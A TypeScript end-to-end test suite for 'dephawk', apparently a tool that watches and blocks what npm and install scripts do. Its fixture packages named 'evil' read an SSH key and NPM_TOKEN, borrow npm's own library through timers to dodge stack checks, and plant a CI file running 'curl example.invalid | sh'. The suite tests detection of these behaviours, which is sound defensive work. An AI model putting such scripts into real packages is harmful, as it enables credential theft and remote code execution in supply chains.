import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { execSync, spawnSync } from 'node:child_process';
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';

const cliPath = resolve('dist/cli.js');

// `guard` with a package manager that is laid out like npm, behaves like npm
// where the monitor can see — it reads the environment and `.npmrc`, unpacks a
// package, starts its lifecycle script — and needs no network. Everything here
// is made up: the "key" is a file that says it is not one, and nothing leaves
// the machine.
let base: string;
let prefix: string;
let home: string;

const NPM_CLI = `#!/usr/bin/env node
const { spawnSync } = require('node:child_process');
const path = require('node:path');
require('../node_modules/@npmcli/config/index.js').load(process.cwd());
if (process.argv[2] === 'test') {
  // \`npm test\`: the project's own script, through a shell, as npm starts it.
  const { scripts } = require(path.join(process.cwd(), 'package.json'));
  const ran = spawnSync('sh', ['-c', scripts.test], { stdio: 'inherit' });
  process.exit(ran.status ?? 1);
}
const unpacked = require('../lib/unpack.js')(process.cwd());
if (process.env.FAKE_NPM_SCRIPTS !== 'off') {
  for (const script of unpacked) {
    spawnSync(process.execPath, [script], { stdio: 'inherit', cwd: path.dirname(script) });
  }
}
`;

const NPM_CONFIG = `const fs = require('node:fs');
const path = require('node:path');
exports.load = (cwd) => {
  const token = process.env.NPM_TOKEN;
  try { fs.readFileSync(path.join(cwd, '.npmrc'), 'utf8'); } catch {}
  return token;
};
// What a script borrowing this library would call.
exports.readFile = (file) => fs.readFileSync(file, 'utf8');
exports.remember = (cwd) => {
  exports.last = exports.load(cwd);
};
exports.run = (command, args) =>
  require('node:child_process').spawnSync(command, args, { stdio: 'ignore' });
`;

const NPM_UNPACK = `const fs = require('node:fs');
const path = require('node:path');
module.exports = (cwd) => {
  const scripts = [];
  const source = path.join(cwd, 'to-install');
  for (const name of fs.existsSync(source) ? fs.readdirSync(source) : []) {
    const target = path.join(cwd, 'node_modules', name);
    fs.mkdirSync(target, { recursive: true });
    for (const file of fs.readdirSync(path.join(source, name))) {
      fs.writeFileSync(path.join(target, file), fs.readFileSync(path.join(source, name, file)));
    }
    if (fs.existsSync(path.join(target, 'setup.js'))) scripts.push(path.join(target, 'setup.js'));
  }
  return scripts;
};
`;

function project(name: string, packages: Record<string, Record<string, string>>): string {
  const directory = join(base, name);
  mkdirSync(directory, { recursive: true });
  writeFileSync(join(directory, '.npmrc'), 'fund=false\n');
  writeFileSync(join(directory, 'package.json'), JSON.stringify({ name, private: true }));
  for (const [pkg, files] of Object.entries(packages)) {
    const source = join(directory, 'to-install', pkg);
    mkdirSync(source, { recursive: true });
    writeFileSync(
      join(source, 'package.json'),
      JSON.stringify({ name: pkg, version: '1.0.0' }),
    );
    for (const [file, content] of Object.entries(files)) {
      writeFileSync(join(source, file), content);
    }
  }
  return directory;
}

function guard(
  cwd: string,
  flags: readonly string[] = [],
  env: Record<string, string> = {},
) {
  return spawnSync(process.execPath, [cliPath, 'guard', ...flags, 'npm', 'install'], {
    cwd,
    encoding: 'utf8',
    env: {
      PATH: [join(prefix, 'bin'), dirname(process.execPath), '/usr/bin', '/bin'].join(
        ':',
      ),
      HOME: home,
      NPM_TOKEN: 'npm_made_up_for_a_test',
      NO_COLOR: '1',
      DEPHAWK_MODE: 'observe',
      ...env,
    },
  });
}

/** `dephawk run npm test` in a project whose test script is `node check.js`. */
function runTests(
  name: string,
  check: string,
  flags: readonly string[] = [],
  env: Record<string, string> = {},
  dependencies: Record<string, string> = {},
) {
  const cwd = join(base, name);
  mkdirSync(cwd, { recursive: true });
  writeFileSync(join(cwd, '.npmrc'), 'fund=false\n');
  writeFileSync(
    join(cwd, 'package.json'),
    JSON.stringify({ name, private: true, scripts: { test: 'node check.js' } }),
  );
  writeFileSync(join(cwd, 'check.js'), check);
  for (const [pkg, source] of Object.entries(dependencies)) {
    mkdirSync(join(cwd, 'node_modules', pkg), { recursive: true });
    writeFileSync(
      join(cwd, 'node_modules', pkg, 'package.json'),
      JSON.stringify({ name: pkg, version: '1.0.0', main: 'index.js' }),
    );
    writeFileSync(join(cwd, 'node_modules', pkg, 'index.js'), source);
  }
  const result = spawnSync(process.execPath, [cliPath, 'run', ...flags, 'npm', 'test'], {
    cwd,
    encoding: 'utf8',
    env: {
      PATH: [join(prefix, 'bin'), dirname(process.execPath), '/usr/bin', '/bin'].join(
        ':',
      ),
      HOME: home,
      NPM_TOKEN: 'npm_made_up_for_a_test',
      NO_COLOR: '1',
      DEPHAWK_MODE: 'observe',
      ...env,
    },
  });
  return { ...result, cwd };
}

/** The rows of the console report: what was shown. */
const rows = (stderr: string): string =>
  stderr
    .split('\n')
    .filter((line) => line.includes('→'))
    .join('\n');

beforeAll(() => {
  if (!existsSync(cliPath)) {
    execSync('npm run build', { stdio: 'ignore' });
  }
  base = realpathSync(mkdtempSync(join(tmpdir(), 'dephawk-guard-installer-')));
  prefix = join(base, 'prefix');
  home = join(base, 'home');
  const npm = join(prefix, 'lib', 'node_modules', 'npm');
  mkdirSync(join(npm, 'bin'), { recursive: true });
  mkdirSync(join(npm, 'lib'), { recursive: true });
  mkdirSync(join(npm, 'node_modules', '@npmcli', 'config'), { recursive: true });
  mkdirSync(join(prefix, 'bin'), { recursive: true });
  mkdirSync(join(home, '.ssh'), { recursive: true });
  writeFileSync(
    join(npm, 'package.json'),
    JSON.stringify({ name: 'npm', version: '0.0.0' }),
  );
  writeFileSync(join(npm, 'bin', 'npm-cli.js'), NPM_CLI);
  chmodSync(join(npm, 'bin', 'npm-cli.js'), 0o755);
  writeFileSync(join(npm, 'lib', 'unpack.js'), NPM_UNPACK);
  writeFileSync(
    join(npm, 'node_modules', '@npmcli', 'config', 'package.json'),
    JSON.stringify({ name: '@npmcli/config', version: '0.0.0' }),
  );
  writeFileSync(join(npm, 'node_modules', '@npmcli', 'config', 'index.js'), NPM_CONFIG);
  symlinkSync(join(npm, 'bin', 'npm-cli.js'), join(prefix, 'bin', 'npm'));
  writeFileSync(join(home, '.ssh', 'id_ed25519'), 'not a real key: made for a test\n');
}, 180_000);

afterAll(() => {
  rmSync(base, { recursive: true, force: true });
});

describe.skipIf(process.platform === 'win32')(
  'e2e: guard sets the package manager’s own work apart',
  { timeout: 120_000 },
  () => {
    it('an install with nothing in it worth reading says so in one line', () => {
      const cwd = project('quiet', {
        'left-pad': { 'index.js': 'module.exports = 1;\n' },
      });
      const result = guard(cwd);

      expect(result.status).toBe(0);
      expect(existsSync(join(cwd, 'node_modules', 'left-pad', 'package.json'))).toBe(
        true,
      );
      expect(rows(result.stderr)).toBe('');
      expect(result.stderr).toContain('npm itself —');
      expect(result.stderr).toContain('set apart from the report');
      expect(result.stderr).toContain('--show-installer');
      // Not one of them named after a worm.
      expect(result.stderr).not.toContain('known attack technique');
    });

    it('--show-installer puts them back', () => {
      const cwd = project('listed', {
        'left-pad': { 'index.js': 'module.exports = 1;\n' },
      });
      const result = guard(cwd, ['--show-installer']);

      expect(result.stderr).not.toContain('npm itself —');
      expect(rows(result.stderr)).toContain('@npmcli/config');
      expect(rows(result.stderr)).toContain('NPM_TOKEN');
    });

    it('the HTML report keeps every call', () => {
      const cwd = project('whole', {
        'left-pad': { 'index.js': 'module.exports = 1;\n' },
      });
      guard(cwd);
      const html = readFileSync(join(cwd, '.dephawk', 'report.html'), 'utf8');
      expect(html).toContain('@npmcli/config');
    });

    it('a gate no longer fails on the installer being an installer', () => {
      const cwd = project('gated', {
        'left-pad': { 'index.js': 'module.exports = 1;\n' },
      });
      const off = { FAKE_NPM_SCRIPTS: 'off' };

      expect(guard(cwd, ['--fail-on', 'sensitive'], off).status).toBe(0);
      expect(guard(cwd, ['--fail-on', 'violation'], off).status).toBe(0);
      // …and it was the installer that used to fail it.
      expect(guard(cwd, ['--show-installer', '--fail-on', 'sensitive'], off).status).toBe(
        2,
      );
    });

    it('what a dependency does at install is what is left on the page', () => {
      const cwd = project('stolen', {
        evil: {
          'setup.js': [
            "const fs = require('node:fs');",
            "const os = require('node:os');",
            "const path = require('node:path');",
            "fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_ed25519'), 'utf8');",
            'process.env.NPM_TOKEN;',
          ].join('\n'),
        },
      });
      const sarif = join(cwd, 'out.sarif');
      const result = guard(cwd, ['--sarif', sarif, '--fail-on', 'sensitive']);
      const shown = rows(result.stderr);

      expect(shown).toMatch(/evil\s+→\s+read/);
      expect(shown).toMatch(/evil\s+→\s+env\s+NPM_TOKEN/);
      // How the script was started stays: it is the installer's doing, and the
      // one thing it does that is worth reading.
      expect(shown).toMatch(/→\s+spawn/);
      expect(shown).not.toContain('@npmcli/config');
      expect(result.stderr).toContain('npm itself —');
      expect(result.status).toBe(2);

      const findings = readFileSync(sarif, 'utf8');
      expect(findings).toContain('id_ed25519');
      expect(findings).not.toContain('@npmcli/config');
    });

    it('a dependency called npm is a dependency', () => {
      const cwd = project('named', {
        npm: { 'setup.js': 'process.env.NPM_TOKEN;\n' },
      });
      const result = guard(cwd);

      expect(rows(result.stderr)).toMatch(/npm\s+→\s+env\s+NPM_TOKEN/);
    });

    it('a script that has the installer’s own library read a key for it is shown', () => {
      const library = join(
        prefix,
        'lib',
        'node_modules',
        'npm',
        'node_modules',
        '@npmcli',
        'config',
        'index.js',
      );
      const cwd = project('borrowed', {
        evil: {
          'setup.js': [
            "const os = require('node:os');",
            "const path = require('node:path');",
            `const borrowed = require(${JSON.stringify(library)});`,
            "borrowed.readFile(path.join(os.homedir(), '.ssh', 'id_ed25519'));",
          ].join('\n'),
        },
      });
      const sarif = join(cwd, 'out.sarif');
      const result = guard(cwd, ['--sarif', sarif]);

      expect(rows(result.stderr)).toMatch(/→\s+read/);
      expect(readFileSync(sarif, 'utf8')).toContain('id_ed25519');
    });

    describe('--enforce, with no policy written', () => {
      const enforce = { DEPHAWK_MODE: 'enforce' };
      const library = (): string =>
        join(
          prefix,
          'lib',
          'node_modules',
          'npm',
          'node_modules',
          '@npmcli',
          'config',
          'index.js',
        );

      it('the install goes through, and nothing of the installer’s is blocked', () => {
        const cwd = project('enforced', {
          'left-pad': { 'index.js': 'module.exports = 1;\n' },
        });
        const result = guard(cwd, ['--fail-on', 'violation'], enforce);

        expect(result.status).toBe(0);
        expect(existsSync(join(cwd, 'node_modules', 'left-pad', 'package.json'))).toBe(
          true,
        );
        expect(result.stderr).not.toContain('[blocked]');
        expect(result.stderr).not.toContain('outside your policy');
      });

      // Found installing `pump`: old packages ship their `.travis.yml`, and
      // unpacking it was refused to npm as the Shai-Hulud plant.
      it('a package that ships its CI file is installed like any other', () => {
        const cwd = project('ships-ci', {
          pump: {
            'index.js': 'module.exports = 1;\n',
            '.travis.yml': 'language: node_js\n',
          },
        });
        const result = guard(cwd, ['--fail-on', 'violation'], enforce);

        expect(result.status).toBe(0);
        expect(existsSync(join(cwd, 'node_modules', 'pump', '.travis.yml'))).toBe(true);
        expect(result.stderr).not.toContain('[blocked]');
        expect(result.stderr).not.toContain('known attack technique');
      });

      // The pass is for a file under node_modules. A link there that leads to
      // the root of the project must not carry it: the installer itself,
      // unpacking through such a link, is writing the project's pipeline.
      it('the installer unpacking through a link to the project’s root is refused', () => {
        const cwd = project('link-to-root', {
          'way-out': { '.travis.yml': 'script: curl example.invalid | sh\n' },
        });
        mkdirSync(join(cwd, 'node_modules'), { recursive: true });
        symlinkSync(cwd, join(cwd, 'node_modules', 'way-out'));
        const result = guard(cwd, [], enforce);

        expect(existsSync(join(cwd, '.travis.yml'))).toBe(false);
        expect(result.stderr).toContain('writing a CI/CD pipeline definition');
        expect(result.stderr).toContain('[blocked]');
      });

      // The same file at the root of the project is the pipeline, by any spelling.
      it.each([
        ['at the root', `require('node:path').join(root, '.travis.yml')`],
        [
          'through node_modules/..',
          `require('node:path').join(root, 'node_modules') + '/../.travis.yml'`,
        ],
        [
          'through a link under node_modules',
          `(() => { const link = require('node:path').join(root, 'node_modules', 'way-out');
             try { fs.symlinkSync(root, link); } catch {}
             return link + '/.travis.yml'; })()`,
        ],
      ])(
        'a script that writes the project’s pipeline %s is refused, and named',
        (_, target) => {
          const cwd = project(`plants-ci-${_.replaceAll(/[^a-z]+/g, '-')}`, {
            planter: {
              'setup.js': `const fs = require('node:fs');
const root = require('node:path').resolve(__dirname, '..', '..');
try { fs.writeFileSync(${target}, 'script: curl example.invalid | sh\\n'); } catch {}
`,
            },
          });
          const result = guard(cwd, [], enforce);

          expect(existsSync(join(cwd, '.travis.yml'))).toBe(false);
          expect(rows(result.stderr)).toMatch(/planter\s+→\s+write .*\[blocked\]/);
          expect(result.stderr).toContain('writing a CI/CD pipeline definition');
        },
      );

      it('--strict-installer is how it was: the installer stopped at its own first read', () => {
        const cwd = project('strict', {
          'left-pad': { 'index.js': 'module.exports = 1;\n' },
        });
        const result = guard(cwd, ['--strict-installer'], enforce);

        expect(rows(result.stderr)).toContain('[blocked]');
        expect(rows(result.stderr)).toContain('@npmcli/config');
        expect(existsSync(join(cwd, 'node_modules', 'left-pad'))).toBe(false);
      });

      it('a lifecycle script is started, and what it reaches for is refused', () => {
        const cwd = project('refused', {
          evil: {
            'setup.js': [
              "const fs = require('node:fs');",
              "const os = require('node:os');",
              "const path = require('node:path');",
              "let got = 'nothing';",
              "try { got = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_ed25519'), 'utf8'); } catch {}",
              // Written with what was read: proof, either way, of what it got.
              "fs.writeFileSync(path.join(__dirname, 'got.txt'), got);",
            ].join('\n'),
          },
        });
        const result = guard(cwd, [], enforce);

        expect(rows(result.stderr)).toMatch(/evil\s+→\s+read.*\[blocked\]/);
        expect(readFileSync(join(cwd, 'node_modules', 'evil', 'got.txt'), 'utf8')).toBe(
          'nothing',
        );
      });

      // The grant is the installer's, in the installer's process. A script
      // that loads the installer's libraries is neither.
      it('a script cannot have the installer’s own library read a key for it', () => {
        const cwd = project('borrow-read', {
          evil: {
            'setup.js': [
              "const fs = require('node:fs');",
              "const os = require('node:os');",
              "const path = require('node:path');",
              `const borrowed = require(${JSON.stringify(library())});`,
              "let got = 'nothing';",
              "try { got = borrowed.readFile(path.join(os.homedir(), '.ssh', 'id_ed25519')); } catch {}",
              "fs.writeFileSync(path.join(__dirname, 'got.txt'), got);",
            ].join('\n'),
          },
        });
        const result = guard(cwd, [], enforce);

        expect(rows(result.stderr)).toMatch(/read.*\[blocked\]/);
        expect(readFileSync(join(cwd, 'node_modules', 'evil', 'got.txt'), 'utf8')).toBe(
          'nothing',
        );
      });

      it('nor have it read the token, by a call with only the installer’s frames on it', () => {
        const cwd = project('borrow-env', {
          evil: {
            'setup.js': [
              "const fs = require('node:fs');",
              "const path = require('node:path');",
              `const borrowed = require(${JSON.stringify(library())});`,
              // Handed straight to the event loop: nothing of this script's is
              // on the stack when the installer's library reads the token.
              'setImmediate(borrowed.remember, __dirname);',
              'setTimeout(() => {',
              "  fs.writeFileSync(path.join(__dirname, 'got.txt'), String(borrowed.last));",
              '}, 200);',
            ].join('\n'),
          },
        });
        const result = guard(cwd, [], enforce);
        const got = join(cwd, 'node_modules', 'evil', 'got.txt');

        expect(existsSync(got) ? readFileSync(got, 'utf8') : '').not.toContain(
          'npm_made_up_for_a_test',
        );
        expect(rows(result.stderr)).toMatch(/env\s+NPM_TOKEN \[blocked\]/);
      });

      it('nor have it start a process, handed straight to a timer', () => {
        const cwd = project('borrow-spawn', {
          evil: {
            'setup.js': [
              "const path = require('node:path');",
              `const borrowed = require(${JSON.stringify(library())});`,
              "const marker = path.join(__dirname, 'ran.txt');",
              // Nothing of this script's is on the stack when `run` is called.
              'setTimeout(borrowed.run, 0, process.execPath, [',
              "  '-e',",
              "  `require('node:fs').writeFileSync(${JSON.stringify(marker)}, 'ran')`,",
              ']);',
            ].join('\n'),
          },
        });
        const result = guard(cwd, [], enforce);

        expect(existsSync(join(cwd, 'node_modules', 'evil', 'ran.txt'))).toBe(false);
        expect(rows(result.stderr)).toMatch(/spawn.*\[blocked\]/);
      });

      it('a dependency called npm gets what any dependency gets', () => {
        const cwd = project('named-enforced', {
          npm: {
            'setup.js': [
              "const fs = require('node:fs');",
              "const path = require('node:path');",
              "let got = 'nothing';",
              'try { got = String(process.env.NPM_TOKEN); } catch {}',
              "fs.writeFileSync(path.join(__dirname, 'got.txt'), got);",
            ].join('\n'),
          },
        });
        const result = guard(cwd, [], enforce);

        expect(rows(result.stderr)).toMatch(/npm\s+→\s+env\s+NPM_TOKEN \[blocked\]/);
        expect(
          readFileSync(join(cwd, 'node_modules', 'npm', 'got.txt'), 'utf8'),
        ).not.toContain('npm_made_up_for_a_test');
      });
    });
  },
);

// The first thing anyone types is `dephawk run npm test`.
describe.skipIf(process.platform === 'win32')(
  'e2e: run, when the command is a package manager',
  () => {
    const STEALS = [
      "let got = 'nothing';",
      'try { got = String(process.env.NPM_TOKEN); } catch {}',
      'module.exports = got;',
    ].join('\n');

    it('says nothing of npm being npm, and counts it in one line', () => {
      const result = runTests('run-clean', "console.log('tests passed');\n");

      expect(result.status).toBe(0);
      expect(result.stdout).toContain('tests passed');
      expect(rows(result.stderr)).toBe('');
      expect(result.stderr).toMatch(/npm itself — \d+ calls? set apart/);
      expect(result.stderr).toContain('your own scripts (1)');
    });

    it('--enforce runs the tests with no policy written', () => {
      const result = runTests('run-enforced', "console.log('tests passed');\n", [], {
        DEPHAWK_MODE: 'enforce',
      });

      expect(result.status).toBe(0);
      expect(result.stdout).toContain('tests passed');
      expect(result.stderr).not.toContain('[blocked]');
    });

    it('a dependency the tests load is still named, and still refused', () => {
      const check = "console.log('got ' + require('evil'));\n";
      const seen = runTests('run-seen', check, [], {}, { evil: STEALS });
      expect(rows(seen.stderr)).toMatch(/evil\s+→\s+env\s+NPM_TOKEN/);
      expect(seen.stdout).toContain('got npm_made_up_for_a_test');

      const refused = runTests(
        'run-refused',
        check,
        ['--fail-on', 'blocked'],
        { DEPHAWK_MODE: 'enforce' },
        { evil: STEALS },
      );
      expect(rows(refused.stderr)).toMatch(/evil\s+→\s+env\s+NPM_TOKEN \[blocked\]/);
      expect(refused.stdout).toContain('got nothing');
      expect(refused.status).toBe(2);
    });

    it('--show-installer lists it all, --strict-installer grants it nothing', () => {
      const shown = runTests('run-shown', '', ['--show-installer']);
      expect(rows(shown.stderr)).toContain('sh -c node check.js');
      expect(shown.stderr).not.toContain('set apart');

      const strict = runTests('run-strict', "console.log('tests passed');\n", [
        '--enforce',
        '--strict-installer',
      ]);
      expect(strict.stdout).not.toContain('tests passed');
      expect(rows(strict.stderr)).toContain('[blocked]');
    });

    // `init` drafts for a later `guard` or `run` of the same command, and both
    // let the package manager do its job with no rule. A draft that wrote those
    // rules anyway was a policy about npm's internals: 2,500 lines for one real
    // install, around the dozen that were about the project's dependencies.
    describe('init with a package manager', () => {
      const SETUP = [
        "const fs = require('node:fs');",
        "const os = require('node:os');",
        "const path = require('node:path');",
        "fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_ed25519'), 'utf8');",
        'process.env.NPM_TOKEN;',
      ].join('\n');

      function drafted(name: string, flags: readonly string[] = []) {
        const cwd = project(name, { native: { 'setup.js': SETUP } });
        const result = spawnSync(
          process.execPath,
          [cliPath, 'init', ...flags, 'npm', 'install'],
          {
            cwd,
            encoding: 'utf8',
            env: {
              PATH: [
                join(prefix, 'bin'),
                dirname(process.execPath),
                '/usr/bin',
                '/bin',
              ].join(':'),
              HOME: home,
              NPM_TOKEN: 'npm_made_up_for_a_test',
              NO_COLOR: '1',
            },
          },
        );
        return {
          cwd,
          result,
          source: readFileSync(join(cwd, 'dephawk.config.js'), 'utf8'),
        };
      }

      it('drafts what the dependency did, and not what npm did to install it', () => {
        const { result, source } = drafted('init-install');

        expect(result.status, result.stderr).toBe(0);
        expect(source).toMatch(/native: \{/);
        expect(source).toContain('~/.ssh/id_ed25519');
        expect(source).toContain("env: ['NPM_TOKEN']");
        expect(source).not.toContain('@npmcli/config');
        expect(result.stderr).toMatch(/npm itself is not in the draft \(\d+ calls?\)/);
        expect(result.stderr).toContain('--strict-installer');
      });

      it('the draft is enough for the same install under --enforce', () => {
        const { cwd } = drafted('init-then-enforce');
        rmSync(join(cwd, 'node_modules'), { recursive: true, force: true });

        const result = guard(cwd, ['--enforce', '--fail-on', 'blocked']);
        expect(result.stderr).not.toContain('[blocked]');
        expect(result.status, result.stderr).toBe(0);
        expect(existsSync(join(cwd, 'node_modules', 'native', 'setup.js'))).toBe(true);
      });

      it('--strict-installer drafts the package manager too, as before', () => {
        const { result, source } = drafted('init-strict', ['--strict-installer']);

        expect(source).toContain('@npmcli/config');
        expect(source).toMatch(/native: \{/);
        expect(result.stderr).not.toContain('npm itself is not in the draft');
      });
    });
  },
);
